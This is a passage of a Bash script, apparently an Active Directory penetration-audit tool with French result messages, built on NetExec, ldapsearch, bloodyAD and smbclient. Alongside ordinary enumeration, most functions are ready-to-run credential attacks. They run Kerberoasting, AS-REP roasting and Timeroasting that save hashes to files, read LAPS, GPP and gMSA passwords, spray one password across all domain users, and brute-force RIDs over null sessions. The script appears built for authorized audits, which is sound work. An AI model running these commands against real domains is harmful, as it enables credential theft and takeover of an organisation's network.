		nxc ldap $DC -d $domain -u $user -p $password --users | awk '{print $5}' | grep -vE '[*]|[+]|krbtgt|-Username-' | tee AD/DC_"$DC"_users
	done
	fi
	result
	echo -e "$GREEN AD users collected in AD/DC_*_users $NOCOLOR" | tee -a "$LOG_FILE"
}

function get_AD_groups {
	echo -e "\n$CYAN--Collecting groups...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(objectclass=group)" "" | grep sAMAccountName | grep -oP '(?<=sAMAccountName       ).*' | tee AD/computers.lst
	else
		ldapsearch -H ldap://$dc_ip -D $user@$domain -w $password -x -b "$base_dn" -s sub "(&(objectclass=group))" | grep sAMAccountName: | cut -f2 -d":" | tee AD/computers.lst
	fi
	result
	echo -e "$GREEN AD groups collected in AD/computers.lst $NOCOLOR" | tee -a "$LOG_FILE"
}

function get_AD_computers {
	echo -e "\n$CYAN--Collecting computers...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(objectclass=computer)" "" | grep sAMAccountName | grep -oP '(?<=sAMAccountName       ).*' | tee AD/computers.lst
	else
		ldapsearch -H ldap://$dc_ip -D $user@$domain -w $password -x -b "$base_dn" -s sub "(&(objectclass=computer))" | grep sAMAccountName: | cut -f2 -d":" | tee AD/computers.lst
	fi
	result
	echo -e "$GREEN AD computers collected in AD/computers.lst $NOCOLOR" | tee -a "$LOG_FILE"
}

function get_PRE2K_AD_computers {
	echo -e "\n$CYAN--Checking if we get some Pre2K computers...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=AD/Pre2k_computers.lst
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc ldap $ldap_hosts -d "$domain" -u "$user" -p '$password' -k -M pre2k"
	else
		CMD="nxc ldap $ldap_hosts -d "$domain" -u "$user" -p '$password' -M pre2k"
	fi
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep \"Pre-created computer account\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de machines en Pre2k$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Machines en Pre2K"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] Pre2K checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS L'identification des machines Pre2K" | tee -a "$LOG_FILE"
	fi
}

function LAPS_check {
	echo -e "\n$CYAN--Checking LAPS usage...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		bloodyad --host $dc_ip -d $domain -u $user -p $password -k get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime | tee -a AD/LAPS_usage
	else
		bloodyad --host $dc_ip -d $domain -u $user -p $password get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime | tee -a AD/LAPS_usage
	fi
	result
	echo -e "$GREEN LAPS usage checked, results in AD/LAPS_usage$NOCOLOR" | tee -a "$LOG_FILE"
}

function get_AD_users_desc {
	echo -e "\n$CYAN--Collecting users descriptions...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc ldap $ldap_hosts -d "$domain" -u $user -p $password -k -M get-desc-users | tee AD/users_desc
	else
		nxc ldap $ldap_hosts -d "$domain" -u $user -p $password -M get-desc-users | tee AD/users_desc
	fi
	result
	echo -e "$GREEN AD users descriptions collected in AD/users_desc $NOCOLOR" | tee -a "$LOG_FILE"
}

function get_MAQ {
	echo -e "\n$CYAN--Checking Machine Account Quota...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=AD/MAQ
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc ldap $ldap_hosts -d "$domain" -u "$user" -p "$password" -k -M maq"
	else
		CMD="nxc ldap $ldap_hosts -d "$domain" -u "$user" -p "$password" -M maq"
	fi
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep -oP \"MachineAccountQuota:\s*\K[0-9]+\""
		SCREENSHOT_CMD="cat $TMP_FILE | grep 'MachineAccountQuota'"
		MAQ=$(eval "$CHECK_CMD")
		if [[ -z "$MAQ" ]]
		then
			echo -e "$YELLOW[!] ERREUR DANS LA RECUPERATION DU MAQ" | tee -a "$LOG_FILE"
			echo -e "$RED[-] MAQ not stored in $OUT_FILE$NOCOLOR"  | tee -a "$LOG_FILE"
		elif [[ "$MAQ" -eq 0 ]]
		then
			echo -e "$GREEN[OK] Impossible d'ajouter des comptes de machine au domaine, MAQ détecté : $MAQ$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Possible d'ajouter des comptes de machine au domaine"
    			echo -e "$RED[NOK] $NOM_VULN, MAQ détecté : $MAQ$NOCOLOR" | tee -a "$RESULTS"
    			eval "$SCREENSHOT_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] MAQ stored in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
			echo -e "$YELLOW[!] ERREUR DANS LA RECUPERATION DU MAQ" | tee -a "$LOG_FILE"
	fi
}

function get_privileged_users {
	echo -e "\n$CYAN--Identifying privileged users...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		admin_count_users=$(nxc ldap $dc_hostname -u $user -p $password -k --use-kcache --admin-count | awk '{print $5}' | sed "/^\[\*\]/d" | sed "/^\[+\]/d" | sed '/^-Username-/d')
		psremote_users=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Remote Management Users)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		rdp_users=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Remote Desktop Users)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		sqladmin_users=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=*SQL*)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		backup_operators=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Backup Operators)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		event_log_readers=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Event Log Readers)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		dns_admins=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=DnsAdmin)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		hyperv_admins=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Hyper-V Administrators)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		print_operators=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Print Operators)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		server_operators=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Server Operators)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		account_operators=$(nxc ldap $dc_hostname -u $user -k --kdcHost $dc_hostname --use-kcache --query "(cn=Account Operators)" member | grep member | cut -d',' -f1 | cut -d'=' -f2)
		
	else
		admin_count_users=$(nxc ldap $dc_ip -u $user -p $password --admin-count | awk '{print $5}' | sed "/^\[\*\]/d" | sed "/^\[+\]/d" | sed '/^-Username-/d')
		psremote_users=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Remote Management Users)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		rdp_users=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Remote Desktop Users)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		sqladmin_users=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=*SQL*)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		backup_operators=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Backup Operators)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		event_log_readers=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Event Log Readers)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		dns_admins=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=DnsAdmin)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		hyperv_admins=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Hyper-V Administrators)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		print_operators=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Print Operators)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		server_operators=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Server Operators)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		account_operators=$(ldapsearch -H ldap://$dc_hostname -D $user@$domain -w $password -x -b "$base_dn" "(cn=Account Operators)" member | grep member: | cut -d',' -f1 | cut -d'=' -f2)
		
	fi
	result
	echo -e $YELLOW"\nUsers with admin-count 1 : \n\n$PURPLE$admin_count_users\n" | tee privileged_users.txt
	echo -e $YELLOW"\nUsers who can PsRemote : \n\n$PURPLE$psremote_users\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who can RDP : \n\n$PURPLE$rdp_users\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are SQL Admins : \n\n$PURPLE$sqladmin_users\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Backup Operators : \n\n$PURPLE$backup_operators\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Event Log Readers : \n\n$PURPLE$event_log_readers\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Dns Admins : \n\n$PURPLE$dns_admins\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Hyper-V Admins : \n\n$PURPLE$hyperv_admins\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Print Operators : \n\n$PURPLE$print_operators\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Server Operators : \n\n$PURPLE$server_operators\n$NOCOLOR" | tee -a privileged_users.txt
	echo -e $YELLOW"\nUsers who are Account Operators : \n\n$PURPLE$account_operators\n$NOCOLOR" | tee -a privileged_users.txt
}

function get_shares {
	echo -e "\n$CYAN--Checking SMB shares access as $user...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE_RW=scans/"$user"_readwrite_smb_shares
	OUT_FILE_WO=scans/"$user"_write_smb_shares
	OUT_FILE_RO=scans/"$user"_read_smb_shares
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" -k --shares"
	else
		CMD="nxc smb $smb_hosts -d "$domain" -u "$user" -p "$password" --shares"
	fi
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_RW_CMD="cat $TMP_FILE | grep \"READ,WRITE\""
		CHECK_WO_CMD="cat $TMP_FILE | grep \" WRITE \""
		CHECK_RO_CMD="cat $TMP_FILE | grep \" READ \""
		VULN_RW=$(eval $CHECK_RW_CMD)
		VULN_WO=$(eval $CHECK_WO_CMD)
		VULN_RO=$(eval $CHECK_RO_CMD)
		if [[ -z "$VULN_RW" && -z "$VULN_WO" && -z "$VULN_RO" ]]
		then
			echo -e "$GREEN[OK] Partages SMB non accessibles en lecture_écriture avec le compte "$user"$NOCOLOR" | tee -a "$RESULTS"
		else
			if [[ -n $VULN_RW ]]
			then
				SCREENSHOT_CMD="$CHECK_RW_CMD"
				NOM_VULN="Partages SMB accessible en lecture_écriture avec le compte $user"
				echo -e "$RED[NOK] $NOM_VULN, à éclaircir avec l'audité$NOCOLOR" | tee -a "$RESULTS"
				eval "$CHECK_RW_CMD" > "$OUT_FILE_RW"
    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
				echo -e "$GREEN[+] Read/Write shares for $user stored in $OUT_FILE_RW$NOCOLOR" | tee -a "$LOG_FILE"
			fi
				
			if [[ -n $VULN_WO ]]
			then
				SCREENSHOT_CMD="$CHECK_WO_CMD"
				NOM_VULN="Partage SMB accessible en écriture seule avec le compte $user"
				echo -e "$RED[NOK] $NOM_VULN, à éclaircir avec l'audité$NOCOLOR" | tee -a "$RESULTS"
				eval "$CHECK_WO_CMD" > "$OUT_FILE_WO"
    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
				echo -e "$GREEN[+] Writable only shares for $user stored in $OUT_FILE_WO$NOCOLOR" | tee -a "$LOG_FILE"
			fi
			
			if [[ -n $VULN_RO ]]
			then
				SCREENSHOT_CMD="$CHECK_RO_CMD"
				NOM_VULN="Partage SMB accessible en lecture seule avec le compte $user"
				echo -e "$RED[NOK] $NOM_VULN, à éclaircir avec l'audité$NOCOLOR" | tee -a "$RESULTS"
				eval "$CHECK_RO_CMD" > "$OUT_FILE_RO"
    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
				echo -e "$GREEN[+] Readable only shares for $user stored in $OUT_FILE_RO$NOCOLOR" | tee -a "$LOG_FILE"
			fi
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS LES CHECKS DES PARTAGES ACCESSIBLES" | tee -a "$LOG_FILE"
	fi
}

function null_guest_auth_check {
	echo -e "\n$CYAN--Checking SMB/LDAP Null and Guest auth...$NOCOLOR\n" | tee -a $LOG_FILE
	
	#Guest
	OUT_FILE=scans/guest_enabled_smb
	CMD="nxc smb $smb_hosts -u guest -p '' --shares"
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep \"+\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Comptes Guest désactivés sur SMB$NOCOLOR\n" | tee -a "$RESULTS"
		else
			NOM_VULN="Comptes Guest activés sur SMB"
			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] Hosts where Guest account is enabled stored in $OUT_FILE$NOCOLOR\n"
			
			echo -e "\n$CYAN--Checking SMB shares as Guest...$NOCOLOR\n" | tee -a $LOG_FILE
			OUT_FILE_RW=scans/guest_readwrite_smb_shares
			OUT_FILE_WO=scans/guest_write_smb_shares
			OUT_FILE_RO=scans/guest_read_smb_shares
			CHECK_RW_CMD="cat $TMP_FILE | grep \"READ,WRITE\""
			CHECK_WO_CMD="cat $TMP_FILE | grep \" WRITE \""
			CHECK_RO_CMD="cat $TMP_FILE | grep \" READ \""
			VULN_RW=$(eval $CHECK_RW_CMD)
			VULN_WO=$(eval $CHECK_WO_CMD)
			VULN_RO=$(eval $CHECK_RO_CMD)
			if [[ -z "$VULN_RW" && -z "$VULN_WO" && -z "$VULN_RO" ]]
			then
				echo -e "$GREEN[OK] Partages SMB non accessibles en lecture_écriture avec le compte guest$NOCOLOR" | tee -a "$RESULTS"
			else
				if [[ -n $VULN_RW ]]
				then
					SCREENSHOT_CMD="$CHECK_RW_CMD"
					NOM_VULN="Partages SMB accessible en lecture_écriture avec le compte guest"
					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
					eval "$CHECK_RW_CMD" > "$OUT_FILE_RW"
	    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
					echo -e "$GREEN[+] Read/Write shares for guest stored in $OUT_FILE_RW$NOCOLOR" | tee -a "$LOG_FILE"
				fi
				
				if [[ -n $VULN_WO ]]
				then
					SCREENSHOT_CMD="$CHECK_WO_CMD"
					NOM_VULN="Partage SMB accessible en écriture seule avec le compte guest"
					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
					eval "$CHECK_WO_CMD" > "$OUT_FILE_WO"
	    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
					echo -e "$GREEN[+] Writable only shares for guest stored in $OUT_FILE_WO$NOCOLOR" | tee -a "$LOG_FILE"
				fi
				
				if [[ -n $VULN_RO ]]
				then
					SCREENSHOT_CMD="$CHECK_RO_CMD"
					NOM_VULN="Partage SMB accessible en lecture seule avec le compte guest"
					echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
					eval "$CHECK_RO_CMD" > "$OUT_FILE_RO"
	    				SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD" 
					echo -e "$GREEN[+] Readable only shares for guest stored in $OUT_FILE_RO$NOCOLOR" | tee -a "$LOG_FILE"
				fi
			fi
		fi
	fi
		
	#NULL
	OUT_FILE=scans/null_auth_enabled_smb
	CMD="nxc smb $smb_hosts -u \"\" -p \"\" --rid-brute && nxc smb $smb_hosts -u \"\" -p \"\" --users"
	if RUN_SCAN_RETRY SMB "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep -E \"SidTypeUser|-Username-\" -A 4"
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Null auth désactivée sur SMB$NOCOLOR" | tee -a $RESULTS
		else
			SCREENSHOT_CMD="$CHECK_CMD"
			NOM_VULN="Null auth activée sur SMB"
			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] Hosts where SMB null auth is enabled stored in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	fi
	
	OUT_FILE=scans/null_auth_enabled_ldap
	CMD="nxc ldap $ldap_hosts -u '' -p '' --users"
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep -a \"SidTypeUser\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Null auth désactivée sur LDAP$NOCOLOR" | tee -a $RESULTS
		else
			SCREENSHOT_CMD="$CHECK_CMD"
			NOM_VULN="Null auth activée sur LDAP"
			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] Hosts where LDAP null auth is enabled stored in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	fi
}

function kerberoasting {
	echo -e "\n$CYAN--Checking kerberoastables accounts...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=AD/Kerberoasting.txt
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc ldap $ldap_hosts -k --use-kcache --kdcHost $dc_ip --kerberoasting $OUT_FILE"
	else
		CMD="nxc ldap $ldap_hosts -d "$domain" -u "$user" -p "$password" --kdcHost $dc_ip --kerberoasting $OUT_FILE"
	fi
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep --color=always -o \".\{0,64\}krb5tgs.\{0,57\}\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de comptes kerberoastables$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Comptes kerberoastables"
    			echo -e "$RED[NOK] $NOM_VULN, à remonter si on peut casser les hash.$NOCOLOR" | tee -a "$RESULTS"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] Kerberoastable users checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS L'identification des comptes Kerberoastables" | tee -a "$LOG_FILE"
	fi
}

function asrep_roasting {
	echo -e "\n$CYAN--Checking AS-Reproastable accounts...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=AD/ASREP.txt
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc ldap $ldap_hosts -u "AD/DC_*_users" -p '' -k --kdcHost $dc_ip --asreproast $OUT_FILE"
	else
		CMD="nxc ldap $ldap_hosts -u "AD/DC_*_users" -p '' --kdcHost $dc_ip --asreproast $OUT_FILE"
	fi
	if RUN_SCAN_RETRY LDAP "$CMD"
	then
		CHECK_CMD="cat $TMP_FILE | grep --color=always -o \".\{0,64\}krb5asrep.\{0,55\}\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas de comptes AS-Reproastables$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Comptes AS-Reproastables"
    			echo -e "$RED[NOK] $NOM_VULN$NOCOLOR" | tee -a "$RESULTS"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] AS-Reproastable users checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
	else
		echo -e "$YELLOW[!] ERREUR DANS L'identification des comptes AS-Reproastable" | tee -a "$LOG_FILE"
	fi
}

function timeroasting {
	echo -e "\n$CYAN--Attempting Timeroasting...$NOCOLOR\n" | tee -a "$LOG_FILE"
	nxc smb $dc_ip -M timeroast | grep 'sntp-ms' | cut -f2 -d":" | tee timeroast.hashes
	result
	echo -e "$GREEN Timeroast hashes collected in timeroast.hashes if vulnerable.$NOCOLOR" 
}

function get_GPP_passwords {
	echo -e "\n$CYAN--Retrieving GPP passwords...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then 
		nxc smb $dc_hostname -u $user -p $password -k --use-kcache -M gpp_password
		nxc smb $dc_hostname -u $user -p $password -k --use-kcache -M gpp_autologin
	else
		nxc smb $dc_ip -u $user -p $password -M gpp_password
		nxc smb $dc_hostname -u $user -p $password -M gpp_autologin
	fi	
	result
}

function get_password_policy {
	echo -e "\n$CYAN--Getting the domain password policy...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc smb $dc_hostname -u $user -p $password -k --use-kcache --pass-pol | tee AD/pass_pol
	else
		nxc smb $dc_ip -u $user -p $password --pass-pol | tee AD/pass_pol
	fi
	result
	echo -e "$GREEN Password Policy dumped in AD/pass_pol.$NOCOLOR" | tee -a "$LOG_FILE"
}

function password_spraying {
	echo -e "\n$CYAN--Spraying the given user's password...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc smb $dc_hostname -u ad_users.txt -p $password -k --use-kcache --kdcHost $dc_hostname --continue-on-success | grep +
	else
		nxc smb $dc_ip -u ad_users.txt -p $password --continue-on-success | grep +
	fi
	result
}

function get_gMSA {
	echo -e "\n$CYAN--Getting gMSA...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		nxc ldap $dc_hostname -u $user -p $password -k --use-kcache --gmsa | tee AD/gMSA_accounts.lst
	else
		nxc ldap $dc_ip -u $user -p $password --gmsa | tee AD/gMSA_accounts.lst
	fi
	result
}

function get_delegations {
	echo -e "\n$CYAN--Enumerating delegations...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		#echo -e "$YELLOW Constrained Delegations :$NOCOLOR"
		#nxc ldap $ldap_hosts -d $domain -u $user -p $password -k --find-delegation | tee AD/constrained_delegations
		#echo -e "$YELLOW Unconstrained Delegations :$NOCOLOR"
		#nxc ldap $ldap_hosts -d $domain -u $user -p $password -k "--trusted-for-delegation" | tee AD/unconstrained_delegations
		for TARGET_DOMAIN in $(cat AD/domains.lst)
		do 
			findDelegation.py -k -target-domain $TARGET_DOMAIN "$domain"/"$user":"$password"
		done
	else
		#echo -e "$YELLOW Constrained Delegations :$NOCOLOR"
		#nxc ldap $ldap_hosts -d $domain -u $user -p $password --find-delegation | tee AD/constrained_delegations
		#echo -e "$YELLOW Unconstrained Delegations :$NOCOLOR"
		#nxc ldap $ldap_hosts -d $domain -u $user -p $password "--trusted-for-delegation" | tee AD/unconstrained_delegations
		for TARGET_DOMAIN in $(cat AD/domains.lst)
		do 
			findDelegation.py -target-domain $TARGET_DOMAIN "$domain"/"$user":"$password"
		done
	fi
	result
}

function get_domain_trusts {
	echo -e "\n$CYAN--Enumerating Domain trusts...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		echo -e "$RED Domain trusts not retrieved due to Kerberos, check bloodhound...$NOCOLOR"
	else
		ldapsearch -H ldap://$dc_ip -D $user@$domain -w "$password" -x -b "$base_dn" -s sub "(&(objectClass=trustedDomain))" | tee -a AD/TrustedDomains
		ldapsearch -H ldap://$dc_ip -D $user@$domain -w "$password" -x -b "$base_dn" -s sub "(&(samAccountType=805306370))" | tee -a AD/TrustAccounts
		ldapsearch -H ldap://$dc_ip -D $user@$domain -w "$password" -x -b "$base_dn" -s sub "(&(objectClass=foreignSecurityPrincipal))" | tee -a AD/ForeignSecurityPrincipals
	fi
	result
}

function NETLOGON_writable_check {
	echo -e "\n$CYAN--Checking if NETLOGON shares are writable...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		for DC in $(cat $ldap_hosts)
		do
			echo "\nNETLOGON SHARE FOR $DC :\n" && smbclient //"$DC"/NETLOGON -U "$user"%"$password" -k -c "ls" | tee -a AD/"$DC"_NETLOGON_shares
		done
	else
		for DC in $(cat $ldap_hosts)
		do
			echo "\nNETLOGON SHARE FOR $DC :\n" && smbclient //"$DC"/NETLOGON -U "$user"%"$password" -c "ls" | tee -a AD/"$DC"_NETLOGON_shares
		done
	fi
	result
	echo -e "$GREEN\nNETLOGON shares in AD/DC_NETLOGON_shares $NOCOLOR"
}

function OS_obsolete {
	echo -e "\n$CYAN--Checking obsolete OS...$NOCOLOR\n" | tee -a "$LOG_FILE"
	OUT_FILE=scans/OS_obsoletes.lst
	if [ $auth_protocol == "KERBEROS" ]
	then
		CMD="nxc ldap $ldap_hosts -d $domain -u $user -p $password -k -M obsolete"
	else
		CMD="nxc ldap $ldap_hosts -d $domain -u $user -p $password -M obsolete"
	fi
	RUN_SCAN_RETRY LDAP "$CMD"
		CHECK_CMD="cat $TMP_FILE | grep \"OBSOLETE\" | grep -v \"No Obsolete Hosts Identified\""
		SCREENSHOT_CMD="$CHECK_CMD"
		VULN=$(eval $CHECK_CMD)
		if [[ -z "$VULN" ]]
		then
			echo -e "$GREEN[OK] Pas d'OS obsoletes$NOCOLOR" | tee -a "$RESULTS"
		else
			NOM_VULN="Machines avec OS obsolètes"
    			echo -e "$RED[NOK] $NOM_VULN.$NOCOLOR" | tee -a "$RESULTS"
    			eval "$CHECK_CMD" > "$OUT_FILE"
    			SCREENSHOT "$TMP_FILE" "$NOM_VULN" "$CMD" "$SCREENSHOT_CMD"
			echo -e "$GREEN[+] OS Obsoletes checked and collected in $OUT_FILE$NOCOLOR" | tee -a "$LOG_FILE"
		fi
}

function get_writable_objects {
	echo -e "\n$CYAN--Enumerating writable objects for $user...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
	then
		bloodyad --host $dc_hostname -d $domain -u $user -p $password -k get writable --detail | tee -a AD/"$user"_writable_objects
	else
		bloodyad --host $dc_ip -d $domain -u $user -p $password get writable --detail | tee -a AD/"$user"_writable_objects
	fi
	result
	echo -e "$GREEN\nWritable objects for user $user in AD/"$user"_writable_objects $NOCOLOR"
}

function enum_AV {
	echo -e "\n$CYAN--Enumerating installed AV...$NOCOLOR\n" | tee -a "$LOG_FILE"
	if [ $auth_protocol == "KERBEROS" ]
